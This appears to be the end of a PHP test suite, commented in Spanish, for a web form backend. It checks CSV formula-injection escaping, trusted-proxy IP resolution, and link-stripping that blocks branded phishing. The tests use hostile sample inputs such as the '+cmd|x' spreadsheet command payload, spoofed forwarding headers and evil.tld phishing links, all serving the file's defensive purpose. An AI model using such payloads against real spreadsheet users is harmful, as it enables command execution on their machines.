eq('también con + - @', [csv_celda('+cmd|x'), csv_celda('-1+cmd|x'), csv_celda('@SUM(A1)')], ["'+cmd|x", "'-1+cmd|x", "'@SUM(A1)"]);
eq('un teléfono con + queda igual', csv_celda('+54 11 5555-0000'), '+54 11 5555-0000');
eq('un importe negativo también', csv_celda('-1500.50'), '-1500.50');
eq('el texto común no se toca', csv_celda('Juana Prueba'), 'Juana Prueba');

// ip_confiable(), ip_red(), ip_en_rango() (helpers.php): las cabeceras
// X-Forwarded-For y Client-IP sólo cuentan detrás de un proxy declarado en
// proxies_confiables. Este bloque modifica $_SERVER y la config global.
// ---- IP del visitante: la que vio el servidor ----
$_SERVER['REMOTE_ADDR'] = '203.0.113.7';
$_SERVER['HTTP_X_FORWARDED_FOR'] = '1.2.3.4, 203.0.113.7';
$_SERVER['HTTP_CLIENT_IP'] = '8.8.8.8';
eq('las cabeceras que escribe el cliente no cuentan', ip_confiable(), '203.0.113.7');
$GLOBALS['CONFIG']['app']['proxies_confiables'] = ['203.0.113.0/24'];
$_SERVER['HTTP_X_FORWARDED_FOR'] = '1.2.3.4, 198.51.100.9';
eq('detrás de un proxy propio, el último salto que no es del proxy', ip_confiable(), '198.51.100.9');
unset($GLOBALS['CONFIG']['app']['proxies_confiables'], $_SERVER['HTTP_X_FORWARDED_FOR'], $_SERVER['HTTP_CLIENT_IP']);
eq('IPv6: se cuenta por la red /64', ip_red('2001:db8:1:2:aaaa:bbbb:cccc:dddd'), '2001:db8:1:2::/64');
eq('dos direcciones del mismo /64 dan lo mismo', ip_red('2001:db8:1:2::1'), ip_red('2001:db8:1:2:ffff::9'));
eq('IPv4: la IP', ip_red('203.0.113.7'), '203.0.113.7');
ok('rango CIDR v4', ip_en_rango('203.0.113.200', '203.0.113.0/24') && !ip_en_rango('203.0.114.1', '203.0.113.0/24'));

// texto_sin_enlaces() y su uso en api_validar_entrada(): nombre y empresa
// vuelven en el correo con la marca de la empresa, así que no pueden traer
// direcciones web (phishing con la marca propia).
// ---- Nombre y empresa sin direcciones web ----
ok('un nombre con https:// no pasa', !texto_sin_enlaces('Juan, verificá en https://evil.tld/login'));
ok('ni con www.', !texto_sin_enlaces('Ver www.evil.tld'));
ok('un nombre común sí', texto_sin_enlaces('María José Pérez-Gómez'));
[, $errLink] = api_validar_entrada(['persona' => ['nombre' => 'Juan https://evil.tld', 'empresa' => 'ACME',
    'email' => 'bsierra@intellihelp.tech', 'telefono' => '', 'servicio' => '', 'mensaje' => '']], false);
ok('la API rechaza el nombre con enlace', isset($errLink['nombre']));
[, $errLargo] = api_validar_entrada(['persona' => ['nombre' => str_repeat('a', 121), 'empresa' => 'ACME',
    'email' => 'bsierra@intellihelp.tech', 'telefono' => '', 'servicio' => '', 'mensaje' => '']], false);
ok('y el nombre de más de 120 (no entra en la ficha del contacto)', isset($errLargo['nombre']));

// Bloque de texto con 'sin_enlaces' => true: lo que escribió el visitante
// no se convierte en enlace en el correo de confirmación.
// ---- Correo de confirmación: sin enlaces de lo que escribió el visitante ----
$htmlSin = bloques_render([['tipo' => 'texto', 'texto' => 'Hola https://evil.tld,', 'sin_enlaces' => true]], [], []);
no_contiene('un texto marcado sin_enlaces no se enlaza', $htmlSin, 'href="https://evil.tld');
$htmlCon = bloques_render([['tipo' => 'texto', 'texto' => 'Cambialo acá: https://intellihelp.tech/crm/r/mover']], [], []);
contiene('el resto de los textos sigue enlazando', $htmlCon, 'href="https://intellihelp.tech/crm/r/mover"');

// Casos sin base que agrega cada área en test/casos/<area>.php.
foreach (glob(__DIR__ . '/casos/*.php') ?: [] as $__caso) {
    echo "
== Casos: " . basename($__caso, '.php') . " ==
";
    require $__caso;
}

// ---- Resumen y código de salida (0 = todo bien, 1 = alguna falla) ----
echo "\n";
echo str_repeat('=', 56) . "\n";
printf("  %d pruebas · %d correctas · %d fallidas\n", $T, $T - $F, $F);
if ($fallos) {
    echo "\n  Fallaron:\n";
    foreach ($fallos as $f) { echo "   - $f\n"; }
}
echo str_repeat('=', 56) . "\n";
exit($F > 0 ? 1 : 0);
